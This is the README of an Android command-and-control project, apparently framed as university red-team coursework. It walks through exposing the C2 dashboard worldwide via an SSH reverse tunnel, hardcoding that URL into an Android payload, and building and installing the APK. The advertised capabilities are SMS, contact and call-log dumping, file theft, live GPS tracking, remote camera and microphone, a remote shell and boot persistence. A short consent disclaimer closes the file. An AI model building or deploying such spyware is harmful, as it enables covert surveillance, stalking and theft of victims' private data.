# Android C2 Server - Red Team Recon Project

## Overview
A legitimate web-based C2 (Command & Control) dashboard for university cybersecurity coursework. Works on same WiFi, different WiFi, or mobile data anywhere in the world.

## Global Access Options

| Method | Works On | Setup Difficulty | URL Type |
|--------|----------|------------------|----------|
| **Port 8080** | Same WiFi only | Easy | `http://IP:8080` |
| **Port 80** | Same WiFi only | Easy (needs sudo) | `http://IP` |
| **Port 443** | Same WiFi + some firewalls | Medium (needs SSL cert) | `https://IP` |
| **localhost.run** | **ANY WiFi / 4G / Global** | Easy | `https://abc123.lhr.life` |

## Recommended: localhost.run (Global Access)

No router configuration needed. Works from any WiFi, mobile data, or even another country.

### Step 1: Start Server
```bash
cd ~/Desktop/android_c2_dashboard/android_c2_server
./start_server.sh
# Select option [4] for Global Tunnel
```

### Step 2: Create Tunnel (in NEW terminal)
```bash
ssh -R 80:localhost:8080 nokey@localhost.run
```
You'll get a URL like: `https://abc123.lhr.life`

### Step 3: Update Android Payload
Edit `android/app/src/main/java/com/uni/c2/MainActivity.java`:
```java
private static final String SERVER_URL = "https://abc123.lhr.life";
```

### Step 4: Rebuild & Install
```bash
./build_apk.sh
# Copy app-debug.apk to phone and install
```

### Step 5: Access Dashboard
Open the localhost.run URL in any browser, anywhere. The phone will connect from any network.

## Features
| Feature | Description |
|---------|-------------|
| SMS Dump | Extract all SMS messages |
| Contacts | Dump contact list |
| Call Logs | Extract call history |
| File Browser | List and download files |
| Live Location | GPS tracking with map |
| Camera | Capture photos remotely |
| Mic | Record audio remotely |
| Installed Apps | List all applications |
| Remote Shell | Execute shell commands |
| Persistence | Auto-restarts on boot |

## Quick Start (Same WiFi)
```bash
# 1. Setup
cd ~/Desktop/android_c2_dashboard/android_c2_server
chmod +x setup.sh start_server.sh build_apk.sh
./setup.sh

# 2. Start server
./start_server.sh
# Select [1] for port 8080 or [2] for port 80

# 3. Get your IP
ip addr show | grep "inet " | grep -v "127.0.0.1"

# 4. Update Android code with your IP
sed -i "s|YOUR_SERVER_IP|YOUR_IP_HERE|g" android/app/src/main/java/com/uni/c2/MainActivity.java

# 5. Build APK
./build_apk.sh

# 6. Install on phone, grant permissions
```

## Important Notes
- For **authorized security testing only**
- Requires explicit consent from device owner
- Use only on devices you own or have permission to test
- Camera/Mic features need additional implementation for full functionality
- localhost.run URLs change on restart - get a new one each session
